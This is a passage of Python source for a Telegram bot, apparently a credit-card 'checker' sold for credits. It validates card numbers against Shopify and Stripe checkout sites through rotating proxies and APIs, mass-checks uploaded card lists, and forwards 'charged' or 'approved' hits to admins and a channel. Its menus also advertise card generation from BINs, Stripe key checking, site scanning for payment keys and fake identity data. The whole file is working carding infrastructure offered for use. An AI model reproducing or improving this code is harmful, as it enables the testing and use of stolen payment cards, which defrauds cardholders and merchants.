            # 3. 🚨 الفكرة هنا: لو جاء خطأ "All APIs/Proxies failed" أو أي خطأ شبكة/بروكسي
            if "failed" in message_lower or "proxy" in message_lower or "timeout" in message_lower or "api" in message_lower:
                print(f"⚠️ Detected API/Proxy failure! Forcing new Site, Proxy, and API for the next turn...")
                
                # استبعاد الموقع الحالي لأنه قد يكون هو السبب في حظر البروكسي أو فشل الـ API
                if site in available_sites:
                    available_sites.remove(site)
                
                # إعلام الـ API Manager أن الـ API الحالي واجه مشكلة ليقوم بتغييره إجبارياً في الخطوة القادمة
                current_api = result.get('api_used')
                if current_api and current_api != 'None':
                    api_manager.mark_fail(current_api)
            
            # أخطاء المواقع العادية المتوقفة (مثل 402 أو 401 أو خطأ التعرف على السيرفر)
            elif status == 'Site Error' or result.get('retry') or 'returned 402' in message_lower or 'returned 401' in message_lower:
                if site in available_sites:
                    available_sites.remove(site)
            
            # الانتقال للمحاولة القادمة (بعداد جديد وموقع/بروكسي/API مختلفين تلقائياً)
            attempt += 1
            
        except Exception as e:
            log_error(e, f"Error inside check_card_with_retry at attempt {attempt+1}")
            attempt += 1
            
        if attempt < max_retries:
            # إذا كنت تريد تهدئة السرعة لمنع الحظر الفوري للبروكسي الجديد، يمكنك رفع الرقم من 0.1 إلى 1 أو 2 كما تحب
            await asyncio.sleep(0.1) 
            
    if attempts_results:
        last_result = attempts_results[-1].copy()
        last_result['attempts'] = attempts_results
        last_result['all_failed'] = True
        return last_result
        
    return {
        'status': 'Dead',
        'message': 'All available sites/proxies/APIs failed to respond after max retries',
        'card': card,
        'gateway': 'Unknown',
        'price': '-',
        'price_value': 0,
        'api_used': 'None',
        'proxy_used': 'None',
        'attempts': attempts_results,
        'all_failed': True
    }

@tele_bot.message_handler(commands=['start'])
@safe_handler
def start(message):
    user_id = message.from_user.id
    username = message.from_user.username or "User"
    if not is_registered_fast(user_id):
        keyboard = types.InlineKeyboardMarkup()
        keyboard.add(types.InlineKeyboardButton("Register Now", callback_data=f"register_user:{user_id}", style="success", icon_custom_emoji_id="5796588339146528409"))
        welcome_text = f"""👋 <b>Welcome to Shopify Checker Bot!</b>

────────────────
🔐 <b>You are not registered yet!</b>

📝 To use this bot, please register first.

💰 <b>Benefits of Registration:</b>
├ 🆓 Free <code>{DEFAULT_CREDITS}</code> credits
├ 🔍 Access to card checking
├ 📊 Track your credits
└ 🎁 Future rewards

💡 Click the button below to register:
────────────────
💡 Bot DeV @im_porto"""
        if VIDEO_SETTINGS.get('show_on_start', True):
            send_video_with_keyboard(
                message.chat.id,
                caption=premium_emoji(welcome_text),
                keyboard=keyboard
            )
        else:
            tele_bot.reply_to(message, premium_emoji(welcome_text), reply_markup=keyboard)
        return
    credits = get_user_credits_fast(user_id)
    is_prem = is_premium_fast(user_id)
    add_member_fast(user_id, message.from_user.username, message.from_user.first_name)
    plan = "🆓 Free" if not is_prem else "⭐ Premium"
    welcome_text = f"""────────────────
► 👋 Hey @{username}
► Plan: {plan}
► Credits: {credits}
► Shopify Checker 😇
────────────────
<code>/cc</code> · <code>/chk</code> · <code>/credits</code>
────────────────
💡 Bot DeV @im_porto
 Version -»1.0 🚀
────────────────"""
    if VIDEO_SETTINGS.get('show_on_start', True):
        send_video_with_keyboard(
            message.chat.id,
            caption=premium_emoji(welcome_text),
            keyboard=get_main_menu_keyboard(user_id)
        )
    else:
        tele_bot.reply_to(message, premium_emoji(welcome_text), reply_markup=get_main_menu_keyboard(user_id))

@tele_bot.message_handler(commands=['credits'])
@safe_handler
def show_credits(message):
    user_id = message.from_user.id
    credits = get_user_credits(user_id)
    credits_text = f"""💰 <b>Credit Balance</b>

💳 Your Balance: <code>{credits}</code> credits

📊 <b>Costs:</b>
├ 🔍 Card Check: <code>{CHARGE_COST}</code> credits
└ 💎 Charged Hit: <code>{HIT_CHARGE_COST}</code> credits

💡 New users get <code>{DEFAULT_CREDITS}</code> free credits!

🔑 Use <code>/redeem</code> to add more credits"""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("🔄 Refresh", callback_data=f"refresh_credits:{user_id}", style="success", icon_custom_emoji_id="5454074580010295588"))
    tele_bot.reply_to(message, premium_emoji(credits_text), reply_markup=keyboard)

@tele_bot.message_handler(commands=['mysub'])
@safe_handler
def my_subscription_command(message):
    user_id = message.from_user.id
    sub = get_user_subscription(user_id)
    if not sub:
        text = """❌ <b>No Active Subscription</b>

💡 You are using credits for card checking.
📊 Use /credits to check your balance.

📋 Available Plans:
├ daily → 1 day unlimited
├ weekly → 7 days unlimited
└ monthly → 30 days unlimited

👤 Contact an admin to get a subscription."""
        tele_bot.reply_to(message, premium_emoji(text))
        return
    expiry = datetime.fromisoformat(sub['expiry'])
    days_left = (expiry - datetime.now()).days
    hours_left = int((expiry - datetime.now()).total_seconds() / 3600)
    text = f"""✅ <b>Your Subscription</b>

📌 Plan: {sub['plan_name']}
📅 Started: {datetime.fromisoformat(sub['started']).strftime('%Y-%m-%d %H:%M')}
⏱️ Expires: {expiry.strftime('%Y-%m-%d %H:%M')}

⏳ Time Left:
├ {days_left} day(s)
└ {hours_left} hour(s)

🔓 Status: <b>ACTIVE</b> - Unlimited Checking!"""
    tele_bot.reply_to(message, premium_emoji(text))

@tele_bot.message_handler(commands=['st'])
@safe_handler
def stripe_check_command(message):
    user_id = message.from_user.id
    credits = get_user_credits(user_id)
    if credits < CHARGE_COST:
        tele_bot.reply_to(message, premium_emoji(f"❌ Insufficient credits! You need {CHARGE_COST} credits to check a card.\nYour balance: {credits}\nUse /credits to check your balance."))
        return
    try:
        cc_input = message.text.split(' ', 1)[1].strip()
    except IndexError:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/st card|mm|yy|cvv</code>"))
        return
    cards = extract_cc(cc_input)
    if not cards:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid CC format. Usage: <code>/st card|mm|yy|cvv</code>"))
        return
    card = cards[0]
    success, new_balance, msg = deduct_user_credits(user_id, CHARGE_COST)
    if not success:
        tele_bot.reply_to(message, premium_emoji(f"❌ {msg}"))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Stripe Checking <code>{card}</code>...\n💰 Deducted: {CHARGE_COST} credits\n💳 Remaining: {new_balance}"))
    result = run_async(check_stripe_card_async(card))
    brand, bin_type, level, bank, country, flag = run_async(get_bin_info(card.split('|')[0]))
    if result['status'] == 'APPROVED':
        final_resp = f"""💎 <b>STRIPE</b>

💳 CC <code>{result['card']}</code>

📝 Response: {result['message']}
🆔 PM ID: <code>{result.get('payment_method_id', 'N/A')}</code>

🆔 BIN Info {brand} - {bin_type} - {level}
🏦 Bank {bank}
🥰 Country {country} {flag}

💰 Balance: {get_user_credits(user_id)} credits

💡 Made By @im_porto"""
        try:
            tele_bot.send_message(ADMIN_ID[0], premium_emoji(f"💎 <b>STRIPE</b>\n\n<code>{card}</code>\n\n💡 @im_porto"))
        except:
            pass
    elif result['status'] == 'DECLINED':
        final_resp = f"""❌ <b>STRIPE</b>

💳 CC <code>{result['card']}</code>

📝 Response: {result['message']}

🆔 BIN Info {brand} - {bin_type} - {level}
🏦 Bank {bank}
🥰 Country {country} {flag}

💰 Balance: {get_user_credits(user_id)} credits

💡 Made By @im_porto"""
    else:
        final_resp = f"""⚠️ <b>STRIPE {result['status']}</b>

💳 CC <code>{result['card']}</code>

📝 Response: {result['message']}

🆔 BIN Info {brand} - {bin_type} - {level}
🏦 Bank {bank}
🥰 Country {country} {flag}

💰 Balance: {get_user_credits(user_id)} credits

💡 Made By @im_porto"""
    safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(final_resp))

async def check_stripe_card_async(card):
    return check_stripe_card(card)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('register_user:'))
def register_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ This button is not for you!", True)
        return
    if is_registered(user_id):
        safe_answer_callback(call, "✅ You are already registered!", True)
        keyboard = get_main_menu_keyboard(user_id)
        username = call.from_user.username or "User"
        credits = get_user_credits(user_id)
        is_prem = is_premium(user_id)
        plan = "🆓 Free" if not is_prem else "⭐ Premium"
        welcome_text = f"""────────────────
► 👋 Hey @{username}
► Plan: {plan}
► Credits: {credits}
► Shopify Checker
────────────────
<code>/cc</code> · <code>/chk</code> · <code>/credits</code>
──────────────── 
💡 Bot DeV @im_porto
 Version -»1.0 🚀
────────────────"""
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(welcome_text), reply_markup=keyboard)
        return
    username = call.from_user.username or "NoUsername"
    first_name = call.from_user.first_name or "User"
    success = register_user(user_id, username, first_name)
    if success:
        add_user_credits(user_id, DEFAULT_CREDITS)
        for admin in ADMIN_ID:
            try:
                tele_bot.send_message(admin, premium_emoji(f"🆕 <b>New User Registered!</b>\n\n👤 @{username}\n🆔 <code>{user_id}</code>\n📅 {datetime.now().strftime('%Y-%m-%d %H:%M')}"))
            except:
                pass
        keyboard = get_main_menu_keyboard(user_id)
        credits = get_user_credits(user_id)
        is_prem = is_premium(user_id)
        plan = "🆓 Free" if not is_prem else "⭐ Premium"
        welcome_text = f"""────────────────
► 👋 Hey @{username}
► Plan: {plan}
► Credits: {credits}
► Shopify Checker
────────────────
<code>/cc</code> · <code>/chk</code> · <code>/credits</code>
────────────────
💡 Bot DeV @im_porto
  Version -»1.0 🚀
────────────────"""
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(welcome_text), reply_markup=keyboard)
        safe_answer_callback(call, f"✅ Registered successfully! You got {DEFAULT_CREDITS} free credits! 🎉", show_alert=True)
    else:
        safe_answer_callback(call, "❌ Registration failed! Please try again.", show_alert=True)

@tele_bot.callback_query_handler(func=lambda call: call.data == "show_cmds")
def show_commands_callback(call):
    commands_text = """📋 User Commands

🛒 Shopify Checker
├─ <code>/cc cc|mm|yy|cvv</code> → Check single card
├─ <code>/chk</code> → Mass check from .txt file
├─ <code>/st cc|mm|yy|cvv</code> → Stripe checker

💰 Credits
├─ <code>/credits</code> → Check your balance
└─ <code>/redeem Key</code> → Redeem a premium key

🔑 Admin Commands
├─ <code>/addcredits user_id amount</code> → Add credits
├─ <code>/setcredits user_id amount</code> → Set credits
└─ <code>/allcredits</code> → View all users' credits"""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("Back", callback_data="main_menu", style="danger", icon_custom_emoji_id="5253997076169115797"))
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(commands_text), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data == "admin_panel")
def admin_panel_callback(call):
    user_id = call.from_user.id
    if user_id not in ADMIN_ID:
        safe_answer_callback(call, "❌ Access Denied. Admin only.", True)
        return
    admin_text = """🔑 <b>Admin Panel</b>

💰 <b>Credit Management</b>
├─ <code>/addcredits user_id amount</code> → Add credits
├─ <code>/setcredits user_id amount</code> → Set exact balance
└─ <code>/allcredits</code> → View all users

📋 <b>Premium Management</b>
├─ <code>/addpremium user_id</code> → Add user to premium
├─ <code>/removepremium user_id</code> → Remove user from premium
├─ <code>/listpremium</code> → List all premium users
└─ <code>/genkeys amount hours user_limit</code> → Generate premium keys

🌐 <b>Sites Management</b>
├─ <code>/addsites</code> → Reply to .txt file to upload sites
├─ <code>/site</code> → Check & remove dead sites
├─ <code>/rm url</code> → Remove specific site
├─ <code>/getsites</code> → Download current sites.txt
├─ <code>/clearsites</code> → Clear all sites
├─ <code>/addsite url</code> → Add single site
├─ <code>/setfilter shopify_global min-max \"Name\"</code> → Add price filter
├─ <code>/listfilters</code> → View all filters
└─ <code>/removefilter gateway number</code> → Remove a filter

🔌 Proxy Management
├─ <code>/proxy</code> → Check & remove dead proxies
├─ <code>/addproxy</code> → Add proxies
├─ <code>/chkproxy proxy</code> → Check single proxy
├─ <code>/rmproxy proxy</code> → Remove single proxy
├─ <code>/rmproxyindex 1,2,3</code> → Remove by index
├─ <code>/clearproxy</code> → Remove all proxies
└─ <code>/getproxy</code> → Get all proxies

📊 <b>Bot Statistics</b>
└─ <code>/stats</code> → Show bot statistics

🔧 <b>Hits Management</b>
├─ <code>/sethits channel_id</code> → Set hits channel
└─ <code>/hits</code> → Toggle hits on/off

🎬 <b>Video Management</b>
└─ <code>/setvideo</code> → Reply to a video to set it as welcome video"""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("Back", callback_data="main_menu", style="danger", icon_custom_emoji_id="5253997076169115797"))
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(admin_text), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data == "main_menu")
def main_menu_callback(call):
    user_id = call.from_user.id
    username = call.from_user.username or "User"
    is_prem = is_premium(user_id)
    credits = get_user_credits(user_id)
    plan = "🆓 Free" if not is_prem else "⭐ Premium"
    welcome_text = f"""────────────────
► 👋 Hey @{username}
► Plan: {plan}
► Credits: {credits}
► Shopify Checker
────────────────
<code>/cc</code> · <code>/chk</code> · <code>/credits</code>
────────────────
💡 Bot DeV @im_porto
  Version -»1.0 🚀
────────────────"""
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(welcome_text), reply_markup=get_main_menu_keyboard(user_id))

@tele_bot.callback_query_handler(func=lambda call: call.data == "tools_menu")
def tools_menu_callback(call):
    tools_text = """🛠️ <b>Tools Menu • Page 1/3</b>

📂 <b>File Management</b>
├─ <code>/split</code> → Split cards into parts
│    <code>/split 500</code> (reply to file)
├─ <code>/merge</code> → Merge multiple files
│    <code>/merge</code> (reply to files)
├─ <code>/collect</code> → Collect cards from messages
│    <code>/collect</code> (then send cards)
└─ <code>/clean</code> → Clean cards (remove expired)
     <code>/clean</code> (reply to file)"""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("Page 2", callback_data="tools_menu_page2", style="primary", icon_custom_emoji_id="6282921960112395274"))
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(tools_text), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data == "tools_menu_page2")
def tools_menu_page2_callback(call):
    tools_text = """🛠️ <b>Tools Menu • Page 2/3</b>

🔍 <b>Lookup Tools</b>
├─ <code>/bin</code> → BIN Information
│    <code>/bin 415920</code>
│    <code>/bin 544422</code>
├─ <code>/sk</code> → Stripe Key Check
│    <code>/sk pk_live_xxxxxxxxxxxx</code>
│    <code>/sk pk_test_xxxxxxxxxxxx</code>
⚡ <b>Generator</b>
└─ <code>/gen</code> → Generate cards
     <code>/gen 415920 10</code>
     <code>/gen 415920|12|2028|123 5</code>"""
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    keyboard.add(types.InlineKeyboardButton("Page 1", callback_data="tools_menu", style="success", icon_custom_emoji_id="6116002900876467707"), types.InlineKeyboardButton(" Page 3", callback_data="tools_menu_page3", style="primary", icon_custom_emoji_id="5305437092019462897"))
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(tools_text), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data == "tools_menu_page3")
def tools_menu_page3_callback(call):
    tools_text = """🛠️ <b>Tools Menu • Page 3/3</b>

🌐 <b>IP & Data Tools</b>

├─ <code>/ip</code> → IP Lookup & Information
│   <code>/ip 8.8.8.8</code>
│   <code>/ip 192.168.1.1</code>
├─ <code>/fake</code> → Generate Fake Data
│    <code>/fake us</code>
│    <code>/fake eg</code>
│    <code>/fake fr</code>
├─ <code>/scg</code> → Scan site for gateways & keys
│    <code>/scg https://example.com</code>
│    <code>/scg example.com</code>
└─ <code>/iban</code> → IBAN Validator & Info
     <code>/iban GB82WEST12345698765432</code>
     <code>/iban DE89370400440532013000</code>"""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("Page 2", callback_data="tools_menu_page2", style="primary", icon_custom_emoji_id="5258217809250372293"))
    keyboard.add(types.InlineKeyboardButton("Back", callback_data="main_menu", style="danger", icon_custom_emoji_id="5253997076169115797"))
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(tools_text), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('refresh_credits:'))
def refresh_credits_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your balance!", True)
        return
    credits = get_user_credits(user_id)
    safe_answer_callback(call, f"💰 Balance: {credits} credits", show_alert=True)

@tele_bot.message_handler(commands=['cc'])
@safe_handler
def single_cc_check(message):
    user_id = message.from_user.id
    credits = get_user_credits(user_id)
    if credits < CHARGE_COST:
        tele_bot.reply_to(message, premium_emoji(f"❌ Insufficient credits! You need {CHARGE_COST} credits to check a card.\nYour balance: {credits}\nUse /credits to check your balance."))
        return
    sites = load_sites()
    proxies = load_proxies()
    if not sites:
        tele_bot.reply_to(message, premium_emoji("❌ No sites available. Please contact admin."))
        return
    if not proxies:
        tele_bot.reply_to(message, premium_emoji("❌ No proxies available!\n\n⚠️ Please contact admin to add proxies."))
        return
    try:
        cc_input = message.text.split(' ', 1)[1].strip()
    except IndexError:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/cc card|mm|yy|cvv</code>"))
        return
    cards = extract_cc(cc_input)
    if not cards:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid CC format. Usage: <code>/cc card|mm|yy|cvv</code>"))
        return
    card = cards[0]
    success, new_balance, msg = deduct_user_credits(user_id, CHARGE_COST)
    if not success:
        tele_bot.reply_to(message, premium_emoji(f"❌ {msg}"))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking <code>{card}</code>...\n💰 Deducted: {CHARGE_COST} credits\n💳 Remaining: {new_balance}"))
    result = run_async(check_card_with_retry(card, sites, proxies, max_retries=MAX_RETRIES))
    brand, bin_type, level, bank, country, flag = run_async(get_bin_info(card.split('|')[0]))
    if result['status'] == 'Charged':
        status_header = "💎 CHARGED"
        deduct_user_credits(user_id, HIT_CHARGE_COST)
        run_async(send_hit_to_channel(result['card'], result['status'], result['message'], result.get('gateway', 'Unknown'), result.get('price', '-')))
    elif result['status'] == 'Approved':
        status_header = "✅ APPROVED"
        run_async(send_hit_to_channel(result['card'], result['status'], result['message'], result.get('gateway', 'Unknown'), result.get('price', '-')))
    else:
        status_header = "❌ DECLINED"
    final_balance = get_user_credits(user_id)
    final_resp = f"""{status_header}

💳 CC <code>{result['card']}</code>

🛒 Gateway {result.get('gateway', 'Unknown')}
📝 Response {result['message'][:150]}
💰 Price {result.get('price', '-')}

🆔 BIN Info {brand} - {bin_type} - {level}
🏦 Bank {bank}
🥰 Country {country} {flag}

💰 Balance: {final_balance} credits

💡 Made By @im_porto"""
    safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(final_resp))

@tele_bot.message_handler(commands=['chk'])
@safe_handler
def check_command(message):
    user_id = message.from_user.id
    credits = get_user_credits(user_id)
    if credits <= 0:
        tele_bot.reply_to(message, premium_emoji(f"❌ Insufficient credits! Your balance: 0\nUse /credits to check or contact admin."))
        return
    run_async(process_file_with_filters(message, user_id))

async def process_file_with_filters(message, user_id):
    if not message.reply_to_message:
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    reply_msg = message.reply_to_message
    if not reply_msg.document or not reply_msg.document.file_name.endswith(".txt"):
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    file_info = tele_bot.get_file(reply_msg.document.file_id)
    file_path = f"temp_{user_id}_{int(time.time())}.txt"
    downloaded_file = tele_bot.download_file(file_info.file_path)
    with open(file_path, "wb") as f:
        f.write(downloaded_file)
    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        cards = extract_cc(content)
        if not cards:
            tele_bot.reply_to(message, premium_emoji("❌ No valid cards found in file."))
            os.remove(file_path)
            return
        TEMP_FILE_DATA[user_id] = {"cards": cards, "file_path": file_path}
        filters = await load_price_filters()
        gateway_filters = filters.get("shopify_global", DEFAULT_FILTERS)
        
        # ============ أزرار مع icon_custom_emoji_id و style فقط (من غير إيموجي عادي) ============
        keyboard = types.InlineKeyboardMarkup(row_width=2)
        row = []
        
        # تعريف كل فلتر مع icon_custom_emoji_id و style (من غير icon عادي)
        filter_configs = [
            {"name": "All Sites", "style": "primary", "emoji_id": "5447602197439218445"},     # 🌐
            {"name": "$1 - $10", "style": "success", "emoji_id": "5116648080787112958"},      # 💰
            {"name": "$1 - $50", "style": "primary", "emoji_id": "5343636681473935403"},      # 💎
            {"name": "$50 - $100", "style": "danger", "emoji_id": "5222148368955877900"},     # 🔥
            {"name": "$100+", "style": "danger", "emoji_id": "5231338559587257737"},          # 💀
        ]
        
        for i, flt in enumerate(gateway_filters):
            # البحث عن التطابق مع الفلتر
            config = None
            for cfg in filter_configs:
                if cfg["name"] == flt["name"]:
                    config = cfg
                    break
            
            if config:
                # فلتر مع icon_custom_emoji_id و style (من غير إيموجي عادي)
                button = types.InlineKeyboardButton(
                    flt['name'],  # النص فقط بدون إيموجي
                    callback_data=f"price_fltr:{i}:{user_id}",
                    style=config["style"],
                    icon_custom_emoji_id=config["emoji_id"]
                )
            else:
                # فلتر مخصص - ألوان متناوبة (من غير إيموجي عادي)
                styles = ["primary", "success", "danger"]
                emoji_ids = [
                    "5447187153274567373",  # 📌
                    "6267298050205553492",  # ⭐
                    "5445350109862720603",  # 👌
                    "5301275719681190738",  # 💡
                ]
                idx = i % len(styles)
                button = types.InlineKeyboardButton(
                    flt['name'],  # النص فقط بدون إيموجي
                    callback_data=f"price_fltr:{i}:{user_id}",
                    style=styles[idx],
                    icon_custom_emoji_id=emoji_ids[idx % len(emoji_ids)]
                )
            
            row.append(button)
            if len(row) == 2:
                keyboard.add(*row)
                row = []
        
        if row:
            keyboard.add(*row)
        
        # زر الإلغاء (من غير إيموجي عادي)
        keyboard.add(
            types.InlineKeyboardButton(
                "Cancel",
                callback_data="cancel_filter",
                style="danger",
                icon_custom_emoji_id="6271674836628541366"  # 🛑
            )
        )
        # ================================================================
        
        tele_bot.reply_to(
            message, 
            premium_emoji(f"📁 File loaded: {len(cards)} cards found!\n💰 Cost per card: {CHARGE_COST} credits\n💳 Your balance: {get_user_credits(user_id)} credits\n\nSelect a price filter:"), 
            reply_markup=keyboard
        )
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))
    finally:
        if os.path.exists(file_path):
            try:
                os.remove(file_path)
            except:
                pass

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('price_fltr:'))
def price_filter_callback(call):
    parts = call.data.split(':')
    filter_index = int(parts[1])
    user_id = int(parts[2])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your filter!", True)
        return
    if user_id not in TEMP_FILE_DATA:
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ Filter not found! Please upload again."))
        return
    try:
        run_async(process_price_filter(call, filter_index, user_id))
    except Exception as e:
        log_error(e, "price_filter_callback")
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"❌ Error: {e}"))

async def process_price_filter(call, filter_index, user_id):
    try:
        filters = await load_price_filters()
        gateway_filters = filters.get('shopify_global', DEFAULT_FILTERS)
        if filter_index >= len(gateway_filters):
            safe_answer_callback(call, "❌ Invalid filter!", True)
            return
        selected_filter = gateway_filters[filter_index]
        file_data = TEMP_FILE_DATA.pop(user_id)
        cards = file_data['cards']
        file_path = file_data.get('file_path', '')
        if os.path.exists(file_path):
            try:
                os.remove(file_path)
            except:
                pass
        sites_data = await load_sites_with_price()
        if not sites_data:
            sites_to_use = load_sites()
            if not sites_to_use:
                safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ No sites found! Please add sites first."))
                return
        else:
            if selected_filter.get('all', False):
                sites_to_use = [s['url'] for s in sites_data]
            else:
                sites_to_use = []
                for s in sites_data:
                    price = s.get('price', 0)
                    if selected_filter['min'] <= price < selected_filter['max']:
                        sites_to_use.append(s['url'])
                if not sites_to_use:
                    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"⚠️ No sites found in range {selected_filter['name']}!\n\n🔄 Using all sites instead."))
                    sites_to_use = [s['url'] for s in sites_data]
        if not sites_to_use:
            safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"❌ No sites available!"))
            return
        status_msg = safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"🚀 Starting check with filter: {selected_filter['name']}\n\n📊 Sites: {len(sites_to_use)}\n💳 Cards: {len(cards)}"))
        if status_msg is None:
            return
        safe_answer_callback(call, f"✅ Started check with {len(sites_to_use)} sites!", False)
        await start_mass_check(user_id, cards, sites_to_use, status_msg)
    except Exception as e:
        log_error(e, "process_price_filter")
        try:
            safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"❌ Error: {e}"))
        except:
            pass

@tele_bot.callback_query_handler(func=lambda call: call.data == "cancel_filter")
def cancel_filter_callback(call):
    user_id = call.from_user.id
    if user_id in TEMP_FILE_DATA:
        file_data = TEMP_FILE_DATA.pop(user_id)
        if os.path.exists(file_data['file_path']):
            try:
                os.remove(file_data['file_path'])
            except:
                pass
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ Cancelled."))
    safe_answer_callback(call, "✅ Cancelled", True)

async def start_mass_check(user_id, cards, sites, message):
    if not sites:
        safe_edit_or_send(user_id, message.message_id, premium_emoji("❌ No sites available!"))
        return
    proxies = load_proxies()
    if not proxies:
        safe_edit_or_send(user_id, message.message_id, premium_emoji("❌ No proxies available!\n\n⚠️ Please contact admin to add proxies!"))
        return
    credits = get_user_credits(user_id)
    status_msg = safe_edit_or_send(user_id, message.message_id, premium_emoji(f"🔥 Starting check for {len(cards)} cards...\n💰 Cost per card: {CHARGE_COST} credits\n💳 Your balance: {credits}"))
    if status_msg is None:
        status_msg = message
    session_key = f"{user_id}_{status_msg.message_id}"
    active_sessions[session_key] = {'paused': False}
    all_results = {
        'charged': [], 'approved': [], 'dead': [], 'errors': [],
        'total': len(cards), 'checked': 0,
        'start_time': time.time(),
        'last_card': '', 'last_response': '', 'last_price': '-', 
        'last_gateway': 'Unknown',
        'last_api': 'Unknown',
        'last_proxy': 'None',
        'last_attempt': 0,
        'attempts_log': []
    }
    try:
        queue = asyncio.Queue()
        for card in cards:
            await queue.put(card)
        last_update_time = [time.time()]
        semaphore = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)
        async def worker():
            while not queue.empty():
                session_state = active_sessions.get(session_key)
                if not session_state:
                    break
                while session_state.get('paused', False):
                    await asyncio.sleep(1.5)
                    session_state = active_sessions.get(session_key)
                    if not session_state:
                        return
                try:
                    card = await queue.get()
                except asyncio.QueueEmpty:
                    break
                async with semaphore:
                    try:
                        success, new_balance, msg = deduct_user_credits(user_id, CHARGE_COST)
                        if not success:
                            all_results['errors'].append({
                                'card': card,
                                'message': f'Insufficient credits: {msg}',
                                'gateway': 'Unknown',
                                'price': '-',
                                'price_value': 0,
                                'api_used': 'None',
                                'proxy_used': 'None',
                                'attempts': []
                            })
                            all_results['checked'] += 1
                            queue.task_done()
                            continue
                        current_sites = load_sites()
                        current_proxies = load_proxies()
                        if not current_sites:
                            all_results['errors'].append({
                                'card': card,
                                'message': 'No sites available',
                                'gateway': 'Unknown',
                                'price': '-',
                                'price_value': 0,
                                'api_used': 'None',
                                'proxy_used': 'None',
                                'attempts': []
                            })
                            all_results['checked'] += 1
                            queue.task_done()
                            continue
                        if not current_proxies:
                            all_results['errors'].append({
                                'card': card,
                                'message': 'No proxies available',
                                'gateway': 'Unknown',
                                'price': '-',
                                'price_value': 0,
                                'api_used': 'None',
                                'proxy_used': 'None',
                                'attempts': []
                            })
                            all_results['checked'] += 1
                            queue.task_done()
                            continue
                        valid_proxy = get_valid_proxy(random.choice(current_proxies) if current_proxies else None)
                        if not valid_proxy:
                            all_results['errors'].append({
                                'card': card,
                                'message': 'No valid proxies available',
                                'gateway': 'Unknown',
                                'price': '-',
                                'price_value': 0,
                                'api_used': 'None',
                                'proxy_used': 'None',
                                'attempts': []
                            })
                            all_results['checked'] += 1
                            queue.task_done()
                            continue
                        res = await check_card_with_retry(card, current_sites.copy(), [valid_proxy], max_retries=MAX_RETRIES + 2)
                        all_results['checked'] += 1
                        all_results['last_card'] = card
                        all_results['last_response'] = res.get('message', '')[:50]
                        all_results['last_price'] = res.get('price', '-')
                        all_results['last_gateway'] = res.get('gateway', 'Unknown')
                        all_results['last_api'] = res.get('api_used', 'Unknown')
                        all_results['last_proxy'] = res.get('proxy_used', 'None')[:30]
                        all_results['last_attempt'] = res.get('attempt', 0)
                        if res.get('attempts'):
                            all_results['attempts_log'] = res.get('attempts')
                        if res['status'] == 'Charged':
                            all_results['charged'].append(res)
                            deduct_user_credits(user_id, HIT_CHARGE_COST)
                            await send_realtime_hit(user_id, res, 'Charged')
                            await send_hit_to_channel(res['card'], res['status'], res['message'], res.get('gateway', 'Unknown'), res.get('price', '-'))
                        elif res['status'] == 'Approved':
                            all_results['approved'].append(res)
                            await send_realtime_hit(user_id, res, 'Approved')
                            await send_hit_to_channel(res['card'], res['status'], res['message'], res.get('gateway', 'Unknown'), res.get('price', '-'))
                        else:
                            response_lower = res.get('message', '').lower()
                            message_text = res.get('message', '')
                            
                            # ✅ التحقق من "All APIs/Proxies failed"
                            if "all apis/proxies failed" in response_lower or "all apis/proxies failed" in message_text.lower():
                                if 'errors' not in all_results:
                                    all_results['errors'] = []
                                all_results['errors'].append(res)
                            # ✅ الكروت التي بها "declined" تذهب إلى Dead
